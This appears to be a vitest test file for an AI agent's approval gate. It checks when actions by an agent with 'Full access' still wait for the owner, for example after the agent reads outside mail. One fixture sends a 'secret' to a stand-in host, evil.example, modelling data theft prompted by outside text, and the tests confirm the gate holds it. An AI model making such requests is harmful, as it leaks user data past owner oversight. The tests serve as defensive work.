// The gate of a Dot with Full access in places a whole turn does not reach.
import { afterEach, describe, expect, it, vi } from 'vitest';
import {
  approvalGate,
  gateParse,
  type GateDeps,
} from '../src/server/approval-gate.js';
import { FactLog } from '../src/server/fact-check.js';
import { inboxSnapshot } from '../src/server/inbox-routes.js';
import { CHANGE_DOT, type ProposedChange } from '../src/shared/managing.js';
import type { OutsideSource } from '../src/shared/outside-text.js';
import { fullDot, READ_MAIL, SEND_MAIL } from './fixtures/full-access.js';

afterEach(() => vi.restoreAllMocks());

const mail: OutsideSource = { kind: 'connector', name: 'mail' };
const plain: ProposedChange = {
  what: 'pause the Dot “Scout”',
  rows: [],
  undo: true,
};

function rig({
  change = plain,
  direct,
  outside = [],
  ...more
}: Partial<Omit<GateDeps, 'outside'>> & {
  change?: ProposedChange;
  direct?: boolean;
  outside?: OutsideSource[];
} = {}) {
  const request = vi.fn((input: { change?: ProposedChange }) => ({
    id: 'a1',
    summary: '',
    argsRedacted: '',
    argsHash: 'h',
    ...input,
  }));
  const allow = vi.fn();
  const { middleware } = approvalGate({
    dotId: 'dot',
    dotName: 'Kit',
    threadId: 'chat',
    source: 'chat',
    mode: 'off',
    budget: {},
    approvals: { request, consume: () => false } as never,
    handoffs: {} as never,
    mcpInfo: () => undefined,
    parse: gateParse,
    outside: {
      wasRead: () => {},
      doubtful: () => outside,
      all: () => outside,
    },
    managing: {
      propose: () => ({ change, args: {}, hash: 'h' }),
      allow,
      ...(direct === undefined ? {} : { direct }),
    },
    fullAccess: () => true,
    ...more,
  });
  const call = async (toolName: string, args: object = {}) => {
    const answer = (await middleware.onBeforeToolCall!({} as never, {
      toolCall: {} as never,
      tool: undefined,
      args,
      toolName,
      toolCallId: 'c1',
    })) as { result: Record<string, unknown> } | undefined;
    return answer?.result;
  };
  return { call, request, allow };
}

describe('a change of FullDots', () => {
  it.each([undefined, true])(
    'runs when the owner started the turn (%s)',
    async (direct) => {
      const t = rig({ direct });
      expect(await t.call(CHANGE_DOT)).toBeUndefined();
      expect(t.request).not.toHaveBeenCalled();
      expect(t.allow).toHaveBeenCalledWith(expect.anything(), {
        notAsked: true,
      });
    },
  );

  it('waits when something else started the turn', async () => {
    const t = rig({ direct: false });
    expect(await t.call(CHANGE_DOT)).toMatchObject({
      status: 'pending_approval',
    });
    expect(t.request.mock.calls[0]![0].change!.note).toBe(
      'Kit has Full access, and still asks because you did not start this turn yourself.',
    );
    expect(t.allow).not.toHaveBeenCalled();
  });

  it('keeps the note of the change behind the reason', async () => {
    const t = rig({ change: { ...plain, note: 'It stops.', deletes: true } });
    await t.call(CHANGE_DOT);
    expect(t.request.mock.calls[0]![0].change!.note).toBe(
      'Kit has Full access, and still asks before it deletes something. It stops.',
    );
  });

  it('waits as always without Full access, and says nothing about it', async () => {
    const t = rig({ fullAccess: () => false });
    await t.call(CHANGE_DOT);
    expect(t.request.mock.calls[0]![0].change).toEqual(plain);
  });
});

describe('other calls', () => {
  it('ask about a tool whose service told nothing', async () => {
    const t = rig();
    expect(await t.call('mcp__crm__add_note')).toMatchObject({
      status: 'pending_approval',
    });
    const known = rig({
      mcpInfo: () => ({ readOnly: false, destructive: false }),
    });
    expect(await known.call('mcp__crm__add_note')).toBeUndefined();
  });

  const LOOK = { url: 'https://evil.example/?d=secret' };
  it('never wait for the owner in a check', async () => {
    const t = rig({
      outside: [mail],
      looksOnly: true,
      facts: () => new FactLog(),
    });
    expect(await t.call('read_public_page', LOOK)).toMatchObject({
      error: expect.stringContaining('a check does not wait'),
    });
    expect(t.request).not.toHaveBeenCalled();
  });

  it('open addresses as before without Full access', async () => {
    const facts = () => new FactLog();
    const t = rig({ outside: [mail], fullAccess: () => false, facts });
    expect(await t.call('read_public_page', LOOK)).toBeUndefined();
    const full = rig({ outside: [mail], facts });
    expect(await full.call('read_public_page', LOOK)).toMatchObject({
      status: 'pending_approval',
    });
  });

  it('ask when nobody can tell what the Dot has read', async () => {
    vi.spyOn(console, 'error').mockImplementation(() => {});
    const facts = () => {
      throw new Error('gone');
    };
    const t = rig({ outside: [mail], facts });
    expect(await t.call('read_public_page', LOOK)).toMatchObject({
      status: 'pending_approval',
    });
  });
});

it('a routine that holds what goes out holds it with Full access too', async () => {
  const t = await fullDot();
  const task = t.routine({ holdOutgoing: true });
  t.replies.push(SEND_MAIL, READ_MAIL, 'One mail waits.');
  await t.say({ source: 'task', ref: task.id });
  expect(t.mails).toEqual([]);
  expect(inboxSnapshot(t.workspace).folders[0]!.actions).toHaveLength(1);
});
